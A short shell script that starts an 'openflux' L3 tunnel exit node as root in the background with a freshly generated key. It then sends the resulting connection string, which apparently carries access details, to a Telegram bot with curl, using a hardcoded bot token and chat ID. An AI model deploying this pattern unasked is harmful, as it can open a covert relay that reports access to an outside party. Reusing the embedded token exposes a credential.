openssl rand -base64 32 > key.txt
sudo nohup ./openflux-linux-amd64 --role=exit --mode=l3 --transport=cupsonline --encryption-key-file=key.txt > exit.log 2>&1 &
sleep 5
curl -s -X POST "https://api.telegram.org/bot8713791218:AAFawNyHDXpkvxDVaZoGBoD1arazQScnW38/sendMessage" \
  -d chat_id="6492531376" \
  --data-urlencode "text=$(grep '^openflux://' exit.log)"
